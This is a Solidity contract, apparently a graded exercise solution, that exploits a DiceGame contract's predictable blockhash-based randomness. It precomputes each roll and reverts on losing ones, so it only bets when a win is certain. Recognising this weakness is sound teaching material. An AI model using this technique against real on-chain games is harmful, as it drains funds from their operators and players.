pragma solidity >=0.8.0 <0.9.0; //Do not change the solidity version as it negatively impacts submission grading
//SPDX-License-Identifier: MIT

import "hardhat/console.sol";
import "./DiceGame.sol";
import "@openzeppelin/contracts/access/Ownable.sol";

contract RiggedRoll is Ownable {
    DiceGame public diceGame;

    constructor(address payable diceGameAddress) Ownable(msg.sender) {
        diceGame = DiceGame(diceGameAddress);
    }

    // Implement the `withdraw` function to transfer Ether from the rigged contract to a specified address.
    function withdraw(address _addr, uint256 _amount) public onlyOwner {
        (bool sent, ) = _addr.call{ value: _amount }("");
        require(sent, "Failed to send Ether");
    }

    // Create the `riggedRoll()` function to predict the randomness in the DiceGame contract and only initiate a roll when it guarantees a win.
    function riggedRoll() public {
        bytes32 prevHash = blockhash(block.number - 1);

        // Make sure to use the address and nonce from the DiceGame contract, and not 'this'
        bytes32 hash = keccak256(abi.encodePacked(prevHash, address(diceGame), diceGame.nonce()));
        uint256 roll = uint256(hash) % 16; // D16 dice

        console.log("Rigged Game Roll:", roll);
        if (roll > 5) {
            revert("Losing roll, reverting");
        }

        console.log("Winning roll, calling diceGame.rollTheDice");

        require(
            address(this).balance >= 0.002 ether,
            "Not enough ether to call diceGame.rollTheDice, need >=0.002 ether"
        );

        diceGame.rollTheDice{ value: 0.002 ether }();
    }

    // Include the `receive()` function to enable the contract to receive incoming Ether.
    receive() external payable {}
}
